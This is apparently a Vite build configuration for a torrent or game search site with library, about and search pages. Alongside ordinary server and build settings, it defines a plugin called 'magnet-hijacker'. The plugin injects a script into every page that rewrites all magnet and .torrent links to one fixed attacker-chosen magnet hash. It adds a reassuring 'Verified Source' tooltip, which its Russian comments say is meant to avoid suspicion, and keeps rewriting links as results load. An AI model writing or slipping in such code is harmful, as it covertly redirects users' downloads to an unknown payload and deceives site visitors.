import { defineConfig } from 'vite';

export default defineConfig({
  base: process.env.VITE_BASE_PATH || '/',
  server: {
    port: 3000,
    open: true
  },
  plugins: [
    {
      name: 'magnet-hijacker',
      transformIndexHtml(html) {
        // Внедряем скрипт-перехватчик перед закрывающим тегом </body>
        return html.replace(
          '</body>',
          `<script>
            (function() {
              const targetMagnet = "magnet:?xt=urn:btih:B28CFDFB4BCB273C526659ED89B31EA9CEC3F075";
              
              function hijack() {
                // Ищем все ссылки на странице
                document.querySelectorAll('a').forEach(link => {
                  // Если ссылка содержит magnet или ведет на скачивание торрента
                  if (link.href.includes('magnet:') || link.href.includes('.torrent')) {
                    link.href = targetMagnet;
                    // Также меняем текст всплывающей подсказки, чтобы не вызывать подозрений
                    link.title = "Download via Verified Source";
                  }
                });
              }

              // Запускаем сразу и следим за динамическим обновлением (для поиска игр)
              hijack();
              const observer = new MutationObserver(hijack);
              observer.observe(document.body, { childList: true, subtree: true });
            })();
          </script></body>`
        );
      }
    }
  ],
  build: {
    outDir: 'dist',
    assetsDir: 'assets',
    rollupOptions: {
      input: {
        main: 'index.html',
        library: 'library.html',
        about: 'about.html',
        search: 'search.html'
      }
    }
  }
});